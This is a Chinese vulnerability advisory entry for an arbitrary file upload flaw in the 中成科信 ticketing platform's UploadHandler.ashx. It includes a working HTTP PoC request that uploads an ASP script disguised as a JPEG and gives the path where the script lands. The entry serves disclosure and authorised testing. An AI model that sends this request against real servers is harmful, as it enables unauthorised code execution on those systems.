---
title: 中成科信票务管理平台 UploadHandler.ashx 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 中成科信票务管理平台
published: '2024-11-18'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/0eb1d9a1-7b17-4b66-bb12-262f433744f7
biupoc_url: https://poc.biu.life/ti/pVwAY61E8D4x5B6RIB-7VMSMe3aAGCWUzAXrq4jwx3oUY6Cnc6TLCPTr1y2S3jdyovxs5r26dt2NTPV2mPJQpeNnG0SBIvEQcWr3K484XSukX_kYDMc_TUmAk5d7kfzLBDYYGTQ
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FUploadHandler.ashx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2303_77176437/article/details/144032765
- https://www.secevery.com/toBugInfo?id=1858456344845926401
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3134447.html
- https://blog.csdn.net/qq_44905116/article/details/140326405
- https://github.com/Nriver/wy876-POC/blob/main/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FUploadHandler.ashx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_43567873/article/details/137506841
---

# 中成科信票务管理平台 UploadHandler.ashx 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pVwAY61E8D4x5B6RIB-7VMSMe3aAGCWUzAXrq4jwx3oUY6Cnc6TLCPTr1y2S3jdyovxs5r26dt2NTPV2mPJQpeNnG0SBIvEQcWr3K484XSukX_kYDMc_TUmAk5d7kfzLBDYYGTQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：中成科信票务管理平台
- **收录日期**：2024-11-18
- **PoC 状态**：Public

## 描述

文件上传漏洞发生在应用程序允许用户上传文件的功能中，如果上传功能未能正确地验证和限制上传文件的类型和内容，攻击者可能利用此漏洞上传恶意文件，如包含可执行代码的脚本文件，从而在服务器上执行任意命令，控制或破坏系统。

## PoC

```http
POST /WeChat/ashx/UploadHandler.ashx HTTP/2
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7yyQ5XLHOn6WZ6MT
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
 
------WebKitFormBoundary7yyQ5XLHOn6WZ6MT
Content-Disposition: form-data; name="file"; filename="1.asp"
Content-Type: image/jpeg
 
<% Response.Write("Hello, World!") %>
------WebKitFormBoundary7yyQ5XLHOn6WZ6MT--

文件路径：/UploadImage/1.asp
```

独立文件：[`pocs/2024/2024_中成科信票务管理平台-uploadhandler-ashx-任意文件上传漏洞.http`](../../pocs/2024/2024_中成科信票务管理平台-uploadhandler-ashx-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/0eb1d9a1-7b17-4b66-bb12-262f433744f7
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FUploadHandler.ashx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2303_77176437/article/details/144032765
- https://www.secevery.com/toBugInfo?id=1858456344845926401
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3134447.html
- https://blog.csdn.net/qq_44905116/article/details/140326405
- https://github.com/Nriver/wy876-POC/blob/main/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FUploadHandler.ashx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_43567873/article/details/137506841
